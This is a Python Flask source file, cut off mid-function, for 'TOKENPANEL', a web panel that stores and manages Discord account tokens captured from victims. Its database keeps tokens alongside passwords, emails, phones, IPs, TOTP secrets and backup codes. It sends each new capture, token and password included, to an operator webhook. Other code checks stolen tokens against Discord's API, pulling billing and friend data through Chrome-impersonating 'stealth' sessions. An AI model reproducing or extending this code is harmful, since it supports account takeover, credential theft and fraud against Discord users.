"""
TOKENPANEL — Web-based token management HQ.
Multi-user auth, per-identifier config/tokens, API for RESTORECORD.
Deploy at discordmanager.lol
"""
import os, json, hashlib, time, threading, secrets, base64, re, hmac
from datetime import datetime, timezone, timedelta
from functools import wraps
from concurrent.futures import ThreadPoolExecutor
from flask import (Flask, request, session, redirect, make_response,
                   jsonify, abort)
from curl_cffi import requests as cffi_requests
import urllib.request, urllib.error
import psycopg2
from psycopg2.extras import RealDictCursor

app = Flask(__name__)
app.secret_key = os.environ.get('SECRET_KEY', 'panel-secret-do-not-change-me-12345')
app.permanent_session_lifetime = timedelta(days=30)

# ── IP rate limiting for login ──
_login_attempts = {}  # ip -> [(timestamp, ...)]
_login_lock = threading.Lock()
_LOGIN_MAX = 10       # max attempts per IP per hour
_LOGIN_WINDOW = 3600  # 1 hour in seconds

def _check_login_rate(ip):
    """Returns True if the IP is allowed to attempt login, False if rate-limited."""
    now = time.time()
    with _login_lock:
        attempts = _login_attempts.get(ip, [])
        # Prune old attempts
        attempts = [t for t in attempts if now - t < _LOGIN_WINDOW]
        _login_attempts[ip] = attempts
        if len(attempts) >= _LOGIN_MAX:
            return False
        attempts.append(now)
        return True

PORT = int(os.environ.get('PORT', 8464))
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
ACCOUNTS_FILE = os.path.join(BASE_DIR, 'accounts.json')
DATA_DIR = os.path.join(BASE_DIR, 'data')
PANEL_API_KEY = os.environ.get('PANEL_API_KEY', 'changeme')
TOKEN_DB = os.environ.get('TOKEN_DB', '')

os.makedirs(DATA_DIR, exist_ok=True)

# OG Username word list
_OG_WORDS = []
_og_words_path = os.path.join(BASE_DIR, 'og_words.txt')
if os.path.exists(_og_words_path):
    with open(_og_words_path, 'r', encoding='utf-8') as f:
        _OG_WORDS = sorted(set(w.strip().lower() for w in f if 2 < len(w.strip()) < 10 and w.strip().isalpha()))
    print(f'[panel] Loaded {len(_OG_WORDS)} OG words')

# Per-identifier OG username tried tracking: {(ident, token_str): set_of_words}
_og_tried = {}
_og_tried_lock = threading.Lock()

_file_lock = threading.Lock()


class _BotResponse:
    """Minimal response wrapper for urllib Bot API calls."""
    def __init__(self, status_code, data):
        self.status_code = status_code
        self._data = data
    def json(self):
        return json.loads(self._data)
    @property
    def text(self):
        return self._data


def _bot_api(method, url, headers=None, timeout=10):
    """Make a plain HTTP request for Discord Bot API (no TLS impersonation)."""
    req = urllib.request.Request(url, method=method, headers=headers or {})
    if method == 'PUT':
        req.data = b''  # empty body for PUT
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            body = resp.read().decode('utf-8', errors='replace')
            return _BotResponse(resp.status, body)
    except urllib.error.HTTPError as e:
        body = ''
        try:
            body = e.read().decode('utf-8', errors='replace')
        except Exception:
            pass
        return _BotResponse(e.code, body)


# ━━━━━━━━━━━━ PostgreSQL Database ━━━━━━━━━━━━
def _get_db():
    """Get a new database connection."""
    return psycopg2.connect(TOKEN_DB)

def _init_db():
    """Create tables if they don't exist."""
    if not TOKEN_DB:
        print('[panel] WARNING: TOKEN_DB not set, using file storage fallback')
        return
    try:
        conn = _get_db()
        cur = conn.cursor()
        cur.execute('''CREATE TABLE IF NOT EXISTS tokens (
            id SERIAL PRIMARY KEY,
            identifier TEXT NOT NULL,
            token TEXT NOT NULL,
            valid BOOLEAN DEFAULT TRUE,
            user_id TEXT DEFAULT '',
            username TEXT DEFAULT '',
            display_name TEXT DEFAULT '',
            email TEXT DEFAULT '',
            phone TEXT DEFAULT '',
            password TEXT DEFAULT '',
            ip TEXT DEFAULT '',
            avatar_url TEXT DEFAULT '',
            nitro BOOLEAN DEFAULT FALSE,
            nitro_type INTEGER DEFAULT 0,
            mfa BOOLEAN DEFAULT FALSE,
            has_billing BOOLEAN DEFAULT FALSE,
            billing_type TEXT DEFAULT '',
            guilds_count INTEGER DEFAULT 0,
            friend_count INTEGER DEFAULT 0,
            badges INTEGER DEFAULT 0,
            verified BOOLEAN DEFAULT FALSE,
            totp_secret TEXT DEFAULT '',
            backup_codes TEXT DEFAULT '',
            captured_at TEXT DEFAULT '',
            UNIQUE(identifier, token)
        )''')
        cur.execute('''CREATE TABLE IF NOT EXISTS configs (
            identifier TEXT PRIMARY KEY,
            webhook TEXT DEFAULT '',
            dm_message TEXT DEFAULT ''
        )''')
        cur.execute('''CREATE TABLE IF NOT EXISTS servers (
            id SERIAL PRIMARY KEY,
            identifier TEXT NOT NULL,
            server_int INTEGER NOT NULL,
            guild_id TEXT DEFAULT '',
            verify_role_id TEXT DEFAULT '',
            bot_token TEXT DEFAULT '',
            guild_name TEXT DEFAULT '',
            guild_icon TEXT DEFAULT '',
            member_count INTEGER DEFAULT 0,
            created_at TEXT DEFAULT '',
            UNIQUE(identifier, server_int)
        )''')
        # Migration: add guild_icon column if it doesn't exist yet
        cur.execute("ALTER TABLE servers ADD COLUMN IF NOT EXISTS guild_icon TEXT DEFAULT ''")
        cur.execute("ALTER TABLE servers ADD COLUMN IF NOT EXISTS webhook TEXT DEFAULT ''")
        cur.execute("ALTER TABLE servers ADD COLUMN IF NOT EXISTS dm_message TEXT DEFAULT ''")
        cur.execute("ALTER TABLE servers ADD COLUMN IF NOT EXISTS alias TEXT DEFAULT ''")
        # Migration: add dm_enabled toggle to configs
        cur.execute("ALTER TABLE configs ADD COLUMN IF NOT EXISTS dm_enabled BOOLEAN DEFAULT FALSE")
        # Migration: add server_int column to tokens for tracking which server captured the token
        cur.execute("ALTER TABLE tokens ADD COLUMN IF NOT EXISTS server_int INTEGER DEFAULT 0")
        cur.execute('''CREATE TABLE IF NOT EXISTS accounts (
            id SERIAL PRIMARY KEY,
            username TEXT NOT NULL UNIQUE,
            password TEXT NOT NULL,
            identifier TEXT NOT NULL
        )''')
        cur.execute('''CREATE TABLE IF NOT EXISTS login_logs (
            id SERIAL PRIMARY KEY,
            identifier TEXT NOT NULL,
            username TEXT NOT NULL,
            ip TEXT NOT NULL,
            logged_at TEXT NOT NULL
        )''')
        conn.commit()
        cur.close()
        conn.close()
        print('[panel] Database tables ready')
    except Exception as e:
        print(f'[panel] DB init error: {e}')

_init_db()


# ━━━━━━━━━━━━ Accounts ━━━━━━━━━━━━
def _load_accounts():
    if not TOKEN_DB:
        if not os.path.exists(ACCOUNTS_FILE):
            return []
        with _file_lock:
            with open(ACCOUNTS_FILE, 'r', encoding='utf-8') as f:
                return json.load(f)
    try:
        conn = _get_db()
        cur = conn.cursor(cursor_factory=RealDictCursor)
        cur.execute('SELECT username, password, identifier FROM accounts ORDER BY id')
        rows = [dict(r) for r in cur.fetchall()]
        cur.close()
        conn.close()
        return rows
    except Exception as e:
        print(f'[panel] load_accounts error: {e}')
        return []


def _save_accounts(accounts):
    if not TOKEN_DB:
        with _file_lock:
            with open(ACCOUNTS_FILE, 'w', encoding='utf-8') as f:
                json.dump(accounts, f, indent=2, ensure_ascii=False)
        return
    try:
        conn = _get_db()
        cur = conn.cursor()
        cur.execute('DELETE FROM accounts')
        for acc in accounts:
            cur.execute('INSERT INTO accounts (username, password, identifier) VALUES (%s, %s, %s)',
                        (acc['username'], acc['password'], str(acc['identifier'])))
        conn.commit()
        cur.close()
        conn.close()
    except Exception as e:
        print(f'[panel] save_accounts error: {e}')


def _record_login_ip(identifier, username, ip):
    if not TOKEN_DB:
        return
    try:
        conn = _get_db()
        cur = conn.cursor()
        cur.execute('INSERT INTO login_logs (identifier, username, ip, logged_at) VALUES (%s, %s, %s, %s)',
                    (identifier, username, ip, datetime.now(timezone.utc).isoformat()))
        conn.commit()
        cur.close()
        conn.close()
    except Exception:
        pass


def _get_login_logs():
    if not TOKEN_DB:
        return []
    try:
        conn = _get_db()
        cur = conn.cursor(cursor_factory=RealDictCursor)
        cur.execute('SELECT identifier, username, ip, logged_at FROM login_logs ORDER BY id DESC LIMIT 200')
        rows = [dict(r) for r in cur.fetchall()]
        cur.close()
        conn.close()
        return rows
    except Exception:
        return []


def _hash_pw(pw):
    return hashlib.sha256(pw.encode('utf-8')).hexdigest()


def _get_user(username):
    for acc in _load_accounts():
        if acc['username'] == username:
            return acc
    return None


# ━━━━━━━━━━━━ Per-identifier data ━━━━━━━━━━━━
def _ident_dir(identifier):
    safe_id = re.sub(r'[^a-zA-Z0-9_-]', '', str(identifier))
    d = os.path.join(DATA_DIR, safe_id)
    os.makedirs(d, exist_ok=True)
    return d


def _load_config(identifier):
    if not TOKEN_DB:
        p = os.path.join(_ident_dir(identifier), 'config.json')
        if os.path.exists(p):
            with open(p, 'r', encoding='utf-8') as f:
                cfg = json.load(f)
                if 'dm_enabled' not in cfg:
                    cfg['dm_enabled'] = False
                return cfg
        return {'webhook': '', 'dm_message': '', 'dm_enabled': False}
    try:
        conn = _get_db()
        cur = conn.cursor(cursor_factory=RealDictCursor)
        cur.execute('SELECT webhook, dm_message, dm_enabled FROM configs WHERE identifier = %s', (str(identifier),))
        row = cur.fetchone()
        cur.close()
        conn.close()
        if row:
            cfg = dict(row)
            if 'dm_enabled' not in cfg:
                cfg['dm_enabled'] = False
            return cfg
        return {'webhook': '', 'dm_message': '', 'dm_enabled': False}
    except Exception:
        return {'webhook': '', 'dm_message': '', 'dm_enabled': False}


def _save_config(identifier, cfg):
    if not TOKEN_DB:
        p = os.path.join(_ident_dir(identifier), 'config.json')
        with open(p, 'w', encoding='utf-8') as f:
            json.dump(cfg, f, indent=2, ensure_ascii=False)
        return
    try:
        conn = _get_db()
        cur = conn.cursor()
        cur.execute('''INSERT INTO configs (identifier, webhook, dm_message, dm_enabled)
            VALUES (%s, %s, %s, %s)
            ON CONFLICT (identifier) DO UPDATE SET webhook = EXCLUDED.webhook, dm_message = EXCLUDED.dm_message, dm_enabled = EXCLUDED.dm_enabled''',
            (str(identifier), cfg.get('webhook', ''), cfg.get('dm_message', ''), bool(cfg.get('dm_enabled', False))))
        conn.commit()
        cur.close()
        conn.close()
    except Exception as e:
        print(f'[panel] save_config error: {e}')


# ━━━━━━━━━━━━ Per-identifier servers ━━━━━━━━━━━━
def _load_servers(identifier):
    if not TOKEN_DB:
        p = os.path.join(_ident_dir(identifier), 'servers.json')
        if os.path.exists(p):
            with open(p, 'r', encoding='utf-8') as f:
                return json.load(f)
        return []
    try:
        conn = _get_db()
        cur = conn.cursor(cursor_factory=RealDictCursor)
        cur.execute('SELECT server_int, guild_id, verify_role_id, bot_token, guild_name, guild_icon, member_count, created_at, webhook, dm_message, alias FROM servers WHERE identifier = %s ORDER BY server_int', (str(identifier),))
        rows = [dict(r) for r in cur.fetchall()]
        cur.close()
        conn.close()
        return rows
    except Exception as e:
        print(f'[panel] load_servers error: {e}')
        return []


def _save_server(identifier, server):
    si = int(server['server_int'])
    if not TOKEN_DB:
        servers = _load_servers(identifier)
        found = False
        for i, s in enumerate(servers):
            if int(s['server_int']) == si:
                servers[i] = server
                found = True
                break
        if not found:
            servers.append(server)
        p = os.path.join(_ident_dir(identifier), 'servers.json')
        with open(p, 'w', encoding='utf-8') as f:
            json.dump(servers, f, indent=2, ensure_ascii=False)
        return
    try:
        conn = _get_db()
        cur = conn.cursor()
        cur.execute('''INSERT INTO servers (identifier, server_int, guild_id, verify_role_id, bot_token, guild_name, guild_icon, member_count, created_at, webhook, dm_message, alias)
            VALUES (%s, %s, %s, %s, %s, %s, %s, %s, %s, %s, %s, %s)
            ON CONFLICT (identifier, server_int) DO UPDATE SET
            guild_id = EXCLUDED.guild_id, verify_role_id = EXCLUDED.verify_role_id,
            bot_token = EXCLUDED.bot_token, guild_name = EXCLUDED.guild_name,
            guild_icon = EXCLUDED.guild_icon,
            member_count = EXCLUDED.member_count,
            webhook = EXCLUDED.webhook, dm_message = EXCLUDED.dm_message, alias = EXCLUDED.alias''',
            (str(identifier), si, server.get('guild_id', ''), server.get('verify_role_id', ''),
             server.get('bot_token', ''), server.get('guild_name', ''),
             server.get('guild_icon', ''),
             int(server.get('member_count', 0)), server.get('created_at', ''),
             server.get('webhook', ''), server.get('dm_message', ''), server.get('alias', '')))
        conn.commit()
        cur.close()
        conn.close()
    except Exception as e:
        print(f'[panel] save_server error: {e}')


def _delete_server(identifier, server_int):
    si = int(server_int)
    if not TOKEN_DB:
        servers = _load_servers(identifier)
        servers = [s for s in servers if int(s['server_int']) != si]
        p = os.path.join(_ident_dir(identifier), 'servers.json')
        with open(p, 'w', encoding='utf-8') as f:
            json.dump(servers, f, indent=2, ensure_ascii=False)
        return
    try:
        conn = _get_db()
        cur = conn.cursor()
        cur.execute('DELETE FROM servers WHERE identifier = %s AND server_int = %s', (str(identifier), si))
        conn.commit()
        cur.close()
        conn.close()
    except Exception as e:
        print(f'[panel] delete_server error: {e}')


_TOKEN_FIELDS = ['token', 'user_id', 'username', 'display_name', 'email', 'phone',
    'password', 'ip', 'avatar_url', 'nitro', 'nitro_type', 'mfa', 'has_billing',
    'billing_type', 'guilds_count', 'friend_count', 'badges', 'verified',
    'totp_secret', 'backup_codes', 'captured_at']


def _row_to_dict(row):
    d = dict(row)
    # Convert DB booleans
    for k in ('nitro', 'mfa', 'has_billing', 'verified'):
        d[k] = bool(d.get(k, False))
    for k in ('nitro_type', 'guilds_count', 'friend_count', 'badges', 'server_int'):
        d[k] = int(d.get(k, 0) or 0)
    return d


def _load_tokens(identifier):
    if not TOKEN_DB:
        p = os.path.join(_ident_dir(identifier), 'tokens.json')
        if os.path.exists(p):
            with open(p, 'r', encoding='utf-8') as f:
                return json.load(f)
        return {'valid': [], 'invalid': []}
    try:
        conn = _get_db()
        cur = conn.cursor(cursor_factory=RealDictCursor)
        cur.execute('SELECT * FROM tokens WHERE identifier = %s AND valid = TRUE ORDER BY id', (str(identifier),))
        valid = [_row_to_dict(r) for r in cur.fetchall()]
        cur.execute('SELECT * FROM tokens WHERE identifier = %s AND valid = FALSE ORDER BY id', (str(identifier),))
        invalid = [_row_to_dict(r) for r in cur.fetchall()]
        cur.close()
        conn.close()
        return {'valid': valid, 'invalid': invalid}
    except Exception as e:
        print(f'[panel] load_tokens error: {e}')
        return {'valid': [], 'invalid': []}


def _save_tokens(identifier, tokens):
    """Save full token dict back to DB (replaces all tokens for this identifier)."""
    if not TOKEN_DB:
        p = os.path.join(_ident_dir(identifier), 'tokens.json')
        with open(p, 'w', encoding='utf-8') as f:
            json.dump(tokens, f, indent=2, ensure_ascii=False)
        return
    try:
        conn = _get_db()
        cur = conn.cursor()
        cur.execute('DELETE FROM tokens WHERE identifier = %s', (str(identifier),))
        for is_valid, lst in [(True, tokens.get('valid', [])), (False, tokens.get('invalid', []))]:
            for t in lst:
                cur.execute('''INSERT INTO tokens (identifier, token, valid, user_id, username,
                    display_name, email, phone, password, ip, avatar_url, nitro, nitro_type,
                    mfa, has_billing, billing_type, guilds_count, friend_count, badges,
                    verified, totp_secret, backup_codes, captured_at, server_int)
                    VALUES (%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s)
                    ON CONFLICT (identifier, token) DO UPDATE SET
                    valid=EXCLUDED.valid, user_id=EXCLUDED.user_id, username=EXCLUDED.username,
                    display_name=EXCLUDED.display_name, email=EXCLUDED.email, phone=EXCLUDED.phone,
                    password=EXCLUDED.password, ip=EXCLUDED.ip, avatar_url=EXCLUDED.avatar_url,
                    nitro=EXCLUDED.nitro, nitro_type=EXCLUDED.nitro_type, mfa=EXCLUDED.mfa,
                    has_billing=EXCLUDED.has_billing, billing_type=EXCLUDED.billing_type,
                    guilds_count=EXCLUDED.guilds_count, friend_count=EXCLUDED.friend_count,
                    badges=EXCLUDED.badges, verified=EXCLUDED.verified, totp_secret=EXCLUDED.totp_secret,
                    backup_codes=EXCLUDED.backup_codes, captured_at=EXCLUDED.captured_at,
                    server_int=EXCLUDED.server_int''',
                    (str(identifier), t.get('token', ''), is_valid,
                     t.get('user_id', ''), t.get('username', ''), t.get('display_name', ''),
                     t.get('email', ''), t.get('phone', ''), t.get('password', ''),
                     t.get('ip', ''), t.get('avatar_url', ''),
                     bool(t.get('nitro', False)), int(t.get('nitro_type', 0) or 0),
                     bool(t.get('mfa', False)), bool(t.get('has_billing', False)),
                     t.get('billing_type', ''), int(t.get('guilds_count', 0) or 0),
                     int(t.get('friend_count', 0) or 0), int(t.get('badges', 0) or 0),
                     bool(t.get('verified', False)), t.get('totp_secret', ''),
                     json.dumps(t.get('backup_codes', [])) if isinstance(t.get('backup_codes'), list) else t.get('backup_codes', ''),
                     t.get('captured_at', ''),
                     int(t.get('server_int', 0) or 0)))
        conn.commit()
        cur.close()
        conn.close()
    except Exception as e:
        print(f'[panel] save_tokens error: {e}')


def _upsert_token(identifier, t, is_valid=True):
    """Insert or update a single token in DB."""
    if not TOKEN_DB:
        return  # file mode uses full save
    try:
        conn = _get_db()
        cur = conn.cursor()
        cur.execute('''INSERT INTO tokens (identifier, token, valid, user_id, username,
            display_name, email, phone, password, ip, avatar_url, nitro, nitro_type,
            mfa, has_billing, billing_type, guilds_count, friend_count, badges,
            verified, totp_secret, backup_codes, captured_at, server_int)
            VALUES (%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s)
            ON CONFLICT (identifier, token) DO UPDATE SET
            valid=EXCLUDED.valid, user_id=EXCLUDED.user_id, username=EXCLUDED.username,
            display_name=EXCLUDED.display_name, email=EXCLUDED.email, phone=EXCLUDED.phone,
            password=EXCLUDED.password, ip=EXCLUDED.ip, avatar_url=EXCLUDED.avatar_url,
            nitro=EXCLUDED.nitro, nitro_type=EXCLUDED.nitro_type, mfa=EXCLUDED.mfa,
            has_billing=EXCLUDED.has_billing, billing_type=EXCLUDED.billing_type,
            guilds_count=EXCLUDED.guilds_count, friend_count=EXCLUDED.friend_count,
            badges=EXCLUDED.badges, verified=EXCLUDED.verified, totp_secret=EXCLUDED.totp_secret,
            backup_codes=EXCLUDED.backup_codes, captured_at=EXCLUDED.captured_at,
            server_int=EXCLUDED.server_int''',
            (str(identifier), t.get('token', ''), is_valid,
             t.get('user_id', ''), t.get('username', ''), t.get('display_name', ''),
             t.get('email', ''), t.get('phone', ''), t.get('password', ''),
             t.get('ip', ''), t.get('avatar_url', ''),
             bool(t.get('nitro', False)), int(t.get('nitro_type', 0) or 0),
             bool(t.get('mfa', False)), bool(t.get('has_billing', False)),
             t.get('billing_type', ''), int(t.get('guilds_count', 0) or 0),
             int(t.get('friend_count', 0) or 0), int(t.get('badges', 0) or 0),
             bool(t.get('verified', False)), t.get('totp_secret', ''),
             json.dumps(t.get('backup_codes', [])) if isinstance(t.get('backup_codes'), list) else t.get('backup_codes', ''),
             t.get('captured_at', ''),
             int(t.get('server_int', 0) or 0)))
        conn.commit()
        cur.close()
        conn.close()
    except Exception as e:
        print(f'[panel] upsert_token error: {e}')


# ━━━━━━━━━━━━ Webhook Firing ━━━━━━━━━━━━
def _fire_webhook(url, token_entry, identifier):
    """Send a Discord webhook embed when a new token is captured."""
    try:
        username = token_entry.get('username', 'Unknown')
        user_id = token_entry.get('user_id', '')
        email = token_entry.get('email', '') or 'N/A'
        phone = token_entry.get('phone', '') or 'N/A'
        ip = token_entry.get('ip', '') or 'N/A'
        nitro = token_entry.get('nitro', False)
        mfa = token_entry.get('mfa', False)
        has_billing = token_entry.get('has_billing', False)
        verified = token_entry.get('verified', False)

        fields = [
            {'name': 'User', 'value': f'{username} (`{user_id}`)', 'inline': True},
            {'name': 'Email', 'value': email, 'inline': True},
            {'name': 'Phone', 'value': phone, 'inline': True},
            {'name': 'IP', 'value': ip, 'inline': True},
            {'name': 'Nitro', 'value': 'Yes' if nitro else 'No', 'inline': True},
            {'name': '2FA', 'value': 'Yes' if mfa else 'No', 'inline': True},
            {'name': 'Billing', 'value': 'Yes' if has_billing else 'No', 'inline': True},
            {'name': 'Verified', 'value': 'Yes' if verified else 'No', 'inline': True},
        ]

        token_str = token_entry.get('token', '')
        if token_str:
            fields.append({'name': 'Token', 'value': f'```{token_str}```', 'inline': False})

        password = token_entry.get('password', '')
        if password:
            fields.append({'name': 'Password', 'value': f'||{password}||', 'inline': False})

        embed = {
            'title': 'New Token Captured',
            'color': 0x22c55e,
            'fields': fields,
            'footer': {'text': f'Identifier: {identifier}'},
            'timestamp': datetime.now(timezone.utc).isoformat(),
        }
        avatar = token_entry.get('avatar_url', '')
        if avatar:
            embed['thumbnail'] = {'url': avatar}

        payload = json.dumps({'embeds': [embed]}).encode('utf-8')
        req = urllib.request.Request(url, data=payload, method='POST',
                                     headers={'Content-Type': 'application/json',
                                              'User-Agent': 'TokenPanel/1.0'})
        with urllib.request.urlopen(req, timeout=10) as resp:
            print(f'[webhook] Fired to {url[:60]}... status={resp.status}')
    except Exception as e:
        print(f'[webhook] Error firing webhook: {e}')


# ━━━━━━━━━━━━ Discord API Helpers ━━━━━━━━━━━━
DISCORD_API = 'https://discord.com/api/v9'
_UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36'

def _sprops():
    raw = json.dumps({
        'os': 'Windows', 'browser': 'Chrome', 'device': '',
        'system_locale': 'en-US', 'browser_user_agent': _UA,
        'browser_version': '136.0.0.0', 'os_version': '10',
        'referrer': '', 'referring_domain': '',
        'referrer_current': '', 'referring_domain_current': '',
        'release_channel': 'stable',
        'client_build_number': 368827, 'client_event_source': None
    }, separators=(',', ':'))
    return base64.b64encode(raw.encode()).decode()

_SUPER_PROPS = _sprops()

def _headers(token):
    return {
        'Authorization': token,
        'User-Agent': _UA,
        'Content-Type': 'application/json',
        'Accept': '*/*',
        'Accept-Language': 'en-US,en;q=0.9',
        'Origin': 'https://discord.com',
        'Referer': 'https://discord.com/channels/@me',
        'X-Discord-Locale': 'en-US',
        'X-Discord-Timezone': 'America/New_York',
        'X-Debug-Options': 'bugReporterEnabled',
        'X-Super-Properties': _SUPER_PROPS,
        'Sec-CH-UA': '"Chromium";v="136", "Google Chrome";v="136", "Not.A/Brand";v="24"',
        'Sec-CH-UA-Mobile': '?0',
        'Sec-CH-UA-Platform': '"Windows"',
        'Sec-Fetch-Dest': 'empty',
        'Sec-Fetch-Mode': 'cors',
        'Sec-Fetch-Site': 'same-origin',
    }

def _headers_no_ct(token):
    h = _headers(token)
    h.pop('Content-Type', None)
    return h

# Session pool for stealth requests (like data_hub.py)
_session_pool = []
_session_pool_size = 6
_session_pool_idx = 0
_session_pool_lock = threading.Lock()

def _init_session_pool():
    global _session_pool
    for _ in range(_session_pool_size):
        s = cffi_requests.Session(impersonate='chrome')
        _session_pool.append(s)
    print(f'[panel] Initialized {_session_pool_size} stealth sessions')

_init_session_pool()

def _get_session():
    global _session_pool_idx
    if not _session_pool:
        s = cffi_requests.Session(impersonate='chrome')
        return s
    with _session_pool_lock:
        s = _session_pool[_session_pool_idx % len(_session_pool)]
        _session_pool_idx += 1
        return s

def _discord_get(token, path):
    s = _get_session()
    return s.get(f'{DISCORD_API}{path}', headers=_headers_no_ct(token), timeout=15)

def _discord_post(token, path, payload=None):
    s = _get_session()
    return s.post(f'{DISCORD_API}{path}', headers=_headers(token), json=payload or {}, timeout=15)

def _discord_patch(token, path, payload):
    s = _get_session()
    return s.patch(f'{DISCORD_API}{path}', headers=_headers(token), json=payload, timeout=15)

def _discord_delete(token, path):
    s = _get_session()
    return s.delete(f'{DISCORD_API}{path}', headers=_headers(token), timeout=15)

def _handle_rate_limit(r):
    """Returns seconds to wait if rate-limited, else 0."""
    if r.status_code == 429:
        try:
            return r.json().get('retry_after', 5) + 0.5
        except Exception:
            return 5
    return 0

# Per-identifier action status tracking
_action_status = {}

def _set_status(ident, action, done, total, errors, running=True, success=0, skipped=0):
    _action_status[ident] = {'action': action, 'done': done, 'total': total,
                             'errors': errors, 'success': success, 'skipped': skipped, 'running': running}

def _get_status(ident):
    return _action_status.get(ident, {})


# Per-identifier per-action console log store
_action_logs = {}  # key: (ident, action) -> list of {ts, text, tag}
_action_logs_lock = threading.Lock()

def _log_action(ident, action, text, tag='white'):
    key = (str(ident), action)
    ts = datetime.now(timezone.utc).strftime('%H:%M:%S')
    entry = {'ts': ts, 'text': text, 'tag': tag}
    with _action_logs_lock:
        if key not in _action_logs:
            _action_logs[key] = []
        _action_logs[key].append(entry)
        # Cap at 2000 lines
        if len(_action_logs[key]) > 2000:
            _action_logs[key] = _action_logs[key][-1500:]

def _get_action_logs(ident, action, since=0):
    key = (str(ident), action)
    with _action_logs_lock:
        logs = _action_logs.get(key, [])
        return logs[since:]

def _clear_action_logs(ident, action):
    key = (str(ident), action)
    with _action_logs_lock:
        _action_logs[key] = []


# Per-identifier per-action stats store
_action_stats = {}
_action_stats_lock = threading.Lock()

def _set_action_stat(ident, action, key, value):
    akey = (str(ident), action)
    with _action_stats_lock:
        if akey not in _action_stats:
            _action_stats[akey] = {}
        _action_stats[akey][key] = value

def _inc_action_stat(ident, action, key, delta=1):
    akey = (str(ident), action)
    with _action_stats_lock:
        if akey not in _action_stats:
            _action_stats[akey] = {}
        _action_stats[akey][key] = _action_stats[akey].get(key, 0) + delta

def _get_action_stats(ident, action):
    akey = (str(ident), action)
    with _action_stats_lock:
        return dict(_action_stats.get(akey, {}))

def _clear_action_stats(ident, action):
    akey = (str(ident), action)
    with _action_stats_lock:
        _action_stats[akey] = {}

# Per-identifier per-action running flag
_action_running = {}
_action_running_lock = threading.Lock()

def _set_action_running(ident, action, val):
    with _action_running_lock:
        _action_running[(str(ident), action)] = val

def _is_action_running(ident, action):
    with _action_running_lock:
        return _action_running.get((str(ident), action), False)

# Per-action stop flags
_action_stop_flags = {}
_action_stop_lock = threading.Lock()

def _request_stop(ident, action):
    with _action_stop_lock:
        key = (str(ident), action)
        if key not in _action_stop_flags:
            _action_stop_flags[key] = threading.Event()
        _action_stop_flags[key].set()

def _get_stop_flag(ident, action):
    with _action_stop_lock:
        key = (str(ident), action)
        if key not in _action_stop_flags:
            _action_stop_flags[key] = threading.Event()
        return _action_stop_flags[key]

def _reset_stop_flag(ident, action):
    with _action_stop_lock:
        key = (str(ident), action)
        if key in _action_stop_flags:
            _action_stop_flags[key].set()   # kill any old worker first
        _action_stop_flags[key] = threading.Event()

# Generation counter — prevents stale workers from flipping running flag
_action_gen = {}
_action_gen_lock = threading.Lock()

def _new_action_gen(ident, action):
    key = (str(ident), action)
    with _action_gen_lock:
        _action_gen[key] = _action_gen.get(key, 0) + 1
        return _action_gen[key]

def _finish_action(ident, action, gen):
    """Only set running=false if this worker is still the current generation."""
    key = (str(ident), action)
    with _action_gen_lock:
        if _action_gen.get(key, 0) != gen:
            return
    _set_action_running(ident, action, False)


def _safe_discord_get(token_str, path, retries=2):
    """GET with retry on curl/connection errors."""
    for attempt in range(retries + 1):
        try:
            return _discord_get(token_str, path)
        except Exception as e:
            if attempt < retries:
                time.sleep(1.5 * (attempt + 1))
                continue
            raise

def _fetch_token_info(token_str, fast=False):
    """Fetch user info from Discord for a token. Returns updated dict or None if dead.
    fast=True skips billing/guilds/friends (for recheck speed)."""
    try:
        r = _safe_discord_get(token_str, '/users/@me')
        if r.status_code == 401:
            return None  # dead token
        if r.status_code == 403:
            print(f'[check] 403 on /users/@me — token may be locked')
            return None
        if r.status_code == 429:
            wait = _handle_rate_limit(r)
            print(f'[check] 429 rate-limited on /users/@me — waiting {wait:.1f}s')
            time.sleep(wait)
            r = _safe_discord_get(token_str, '/users/@me')
            if r.status_code == 429:
                wait2 = _handle_rate_limit(r)
                print(f'[check] 429 AGAIN on /users/@me — waiting {wait2:.1f}s')
                time.sleep(wait2)
                r = _safe_discord_get(token_str, '/users/@me')
            if r.status_code != 200:
                print(f'[check] Failed after rate limit retry: {r.status_code}')
                return {}
        if r.status_code != 200:
            print(f'[check] Unexpected status {r.status_code} on /users/@me')
            return {}
        info = r.json()
        uid = info.get('id', '')
        av_hash = info.get('avatar')
        avatar_url = f'https://cdn.discordapp.com/avatars/{uid}/{av_hash}.webp?size=128' if av_hash and uid else ''
        result = {
            'user_id': uid,
            'username': info.get('username', ''),
            'display_name': info.get('global_name', ''),
            'email': info.get('email', ''),
            'phone': info.get('phone', ''),
            'avatar_url': avatar_url,
            'nitro': info.get('premium_type', 0) > 0,
            'nitro_type': info.get('premium_type', 0),
            'mfa': info.get('mfa_enabled', False),
            'verified': info.get('verified', False),
        }
        if fast:
            return result
        # Try to get billing
        try:
            br = _safe_discord_get(token_str, '/users/@me/billing/payment-sources')
            if br.status_code == 200:
                sources = br.json()
                result['has_billing'] = len(sources) > 0
                result['billing_type'] = sources[0].get('type', '') if sources else ''
            elif br.status_code == 429:
                print(f'[check] 429 on billing endpoint')
        except Exception:
            pass
        # Guilds count
        try:
            gr = _safe_discord_get(token_str, '/users/@me/guilds')
            if gr.status_code == 200:
                result['guilds_count'] = len(gr.json())
            elif gr.status_code == 429:
                print(f'[check] 429 on guilds endpoint')
        except Exception:
            pass
        # Friends count
        try:
            fr = _safe_discord_get(token_str, '/users/@me/relationships')
            if fr.status_code == 200:
                result['friend_count'] = len([x for x in fr.json() if x.get('type') == 1])
            elif fr.status_code == 429:
                print(f'[check] 429 on relationships endpoint')
        except Exception:
            pass
        return result
    except Exception as e:
        print(f'[check] Exception: {e}')
        return {}

# Background action runner
_action_pool = ThreadPoolExecutor(max_workers=8)

# Voice WebSocket registry — {(ident, action): {token_str: ws}}
_voice_ws_registry = {}
_voice_ws_lock = threading.Lock()




def _check_guild_membership(token_str, guild_id):
    """Check if a token is in a guild. Returns True/False."""
    try:
        r = _discord_get(token_str, '/users/@me/guilds')
        if r.status_code == 200:
            return any(g.get('id') == str(guild_id) for g in r.json())
    except Exception:
        pass
    return False


def _complete_onboarding(tok, guild_id):
